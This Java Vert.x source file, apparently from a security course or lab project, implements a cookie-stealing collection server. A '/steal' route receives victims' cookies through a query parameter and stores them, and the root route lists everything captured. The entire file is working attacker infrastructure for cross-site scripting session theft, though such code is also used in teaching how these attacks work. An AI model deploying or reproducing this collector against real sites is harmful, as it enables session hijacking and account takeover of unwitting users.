package pi2.Webserver;

import java.util.ArrayList;
import java.util.List;

import io.vertx.core.Future;
import io.vertx.core.VerticleBase;
import io.vertx.ext.web.Router;
import io.vertx.ext.web.RoutingContext;
import io.vertx.ext.web.handler.BodyHandler;
import org.owasp.html.HtmlPolicyBuilder;
import org.owasp.html.PolicyFactory;

public class MainVerticle extends VerticleBase {
  private final int PORT = 8888;
  private final List<String> cookies = new ArrayList<>();
  private final PolicyFactory sanitizer = new HtmlPolicyBuilder().toFactory();

  /**
   * Cookie-Stealing Route: GET /steal?cookie=[COOKIE]
   */
  private void steal(RoutingContext ctx) {
    var cookie = ctx.queryParam("cookie");
    if (cookie != null && cookie.size() > 0) {
      var sanitized = sanitizer.sanitize(cookie.get(0));
      cookies.add(sanitized);
      ctx.response().setStatusCode(200).end("Thanks!");
    } else {
      ctx.response().setStatusCode(400).end("No cookie found!");
    }
  }

  /**
   * Shows all Cookies in a list: GET /
   */
  private void list(RoutingContext routingContext) {
    StringBuilder sb = new StringBuilder();
    sb.append("Hier die empfangenen Cookies:\n");
    cookies.forEach(cookie -> { sb.append(cookie).append("\n"); });
    routingContext.response()
      .setStatusCode(200)
      .end(sb.toString());
  }


  @Override
  public Future<?> start() {
    var router = Router.router(vertx);
    router.get("/steal")
      .handler(BodyHandler.create())
      .handler(this::steal);
    router.get("/")
      .handler(this::list);

    return vertx.createHttpServer()
      .requestHandler(router)
      .listen(PORT).onSuccess(http -> {
        System.out.println("Webserver started: http://localhost:"+PORT);
      });
  }
}
